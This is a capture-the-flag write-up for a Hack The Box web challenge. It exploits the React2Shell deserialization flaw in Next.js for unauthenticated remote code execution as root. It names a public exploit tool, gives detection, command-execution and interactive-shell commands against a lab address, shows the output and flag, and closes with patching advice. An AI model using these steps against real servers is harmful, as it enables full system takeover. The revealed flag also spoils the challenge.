# Executive Report: HTB ReactOOPS Challenge Resolution

## Summary
Successfully solved the **ReactOOPS** web challenge on Hack The Box, exploiting CVE-2025-55182 (React2Shell) to achieve unauthenticated Remote Code Execution (RCE) as root on a vulnerable Next.js 16.0.6 server.

## Challenge Context
- **Category**: Web / RCE
- **Difficulty**: Very Easy
- **Vulnerability**: CVE-2025-55182 / CVE-2025-66478 :  Missing `hasOwnProperty` check in React Server Components Flight protocol deserialization
- **Target**: TCP/HTTP service on `154.57.164.69:31265`
- **Platform**: Hack The Box

## Problem Statement
NexusAI's React/Next.js application was running a vulnerable version of React Server Components. The server exposed an endpoint that deserialized client-controlled function references without validating that those references only access own properties (not the prototype chain). This allowed attackers to traverse to `Function.prototype` and execute arbitrary code.

## Solution Approach
1. **Enumerate** :  Identified Next.js with RSC via HTTP headers (`X-Powered-By: Next.js`, `Vary: rsc`)
2. **Detect** :  Ran `detect.sh` to confirm vulnerability (HTTP 500 with `E{"digest"` pattern)
3. **Exploit** :  Used `react2shell` tool to send a crafted multipart POST that traverses the prototype chain and invokes `Function.prototype.constructor`
4. **Execute** :  Ran `cat /app/flag.txt` through the RCE channel
5. **Capture** :  Retrieved the flag from `/app/flag.txt`

## Technical Implementation

### CVE-2025-55182 / React2Shell Overview
- Affects: Next.js 16.0.0–16.0.6, React 19.0.0–19.2.0
- React Server Components (RSC) use the "Flight" protocol for server-to-client communication
- The vulnerable function `getOutlinedModel` parses path references like `$1:__proto__:then` without checking `hasOwnProperty`
- This allows accessing `Object.prototype`, `Function.prototype`, and other prototype objects

### Exploit Mechanism
```javascript
// Vulnerable code :  missing hasOwnProperty check
for (let i = 0; i < path.length; i++) {
    obj = obj[path[i]];  // Can traverse __proto__ and constructor
}
```

The attacker crafts a path like `$1:__proto__:constructor` that resolves to `Function`, then provides a payload that the server invokes during await/serialization, executing the attacker's code.

### Exploit Tool
- Source: `https://github.com/freeqaz/react2shell`
- Scripts: `detect.sh` (detection), `exploit-redirect.sh` (command execution), `shell.sh` (interactive shell)

### Key Commands
```bash
# Detection
./detect.sh http://154.57.164.69:31265/

# RCE command execution
./exploit-redirect.sh -q http://154.57.164.69:31265 "cat /app/flag.txt"

# Interactive shell
./shell.sh http://154.57.164.69:31265
```

## Execution Results
```
$ ./detect.sh http://154.57.164.69:31265/
[*] HTTP Status: 500
[!] VULNERABLE - Server returned 500 with E{"digest" pattern

$ ./exploit-redirect.sh -q http://154.57.164.69:31265 "id"
uid=0(root) gid=0(root) groups=0(root)...

$ ./exploit-redirect.sh -q http://154.57.164.69:31265 "cat /app/flag.txt"
HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}
```

## Security Implications
1. **Unauthenticated RCE** :  No credentials required to achieve code execution as root
2. **Prototype pollution** :  Missing property checks in deserialization logic
3. **Server runs as root** :  Compromise = full system takeover
4. **Supply chain risk** :  Popular framework vulnerability affects millions of deployments
5. **Critical CVEs need rapid patching** :  React2Shell was actively exploited in the wild

## Key Learnings
1. Next.js RSC has a Flight protocol that deserializes function references :  trust boundaries are critical
2. `hasOwnProperty` checks prevent prototype chain traversal :  essential for any property access on user-controlled data
3. Server-side deserialization of client input is dangerous :  especially when it leads to function invocation
4. Framework CVEs (React, Next.js) can have severe impact :  keep dependencies patched
5. Even "Very Easy" challenges can involve critical infrastructure vulnerabilities

## Artifacts
- Exploit tool: `react2shell/` (cloned from freeqaz/react2shell)
- Documentation: RUNBOOK.md, WRITEUP.md, POC.md

## Recommendation
1. **Patch immediately** :  Upgrade to Next.js 16.0.7+ / React 19.2.1+
2. **Audit dependencies** :  Track RSC/React versions across all applications
3. **Run servers as non-root** :  Limit blast radius if RCE occurs
4. **Apply security headers and monitoring** :  Detect anomalous POST requests with Flight protocol signatures
5. **Incident response** :  If React2Shell exploitation is suspected, patch and rotate all credentials

## Flag
`HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}`
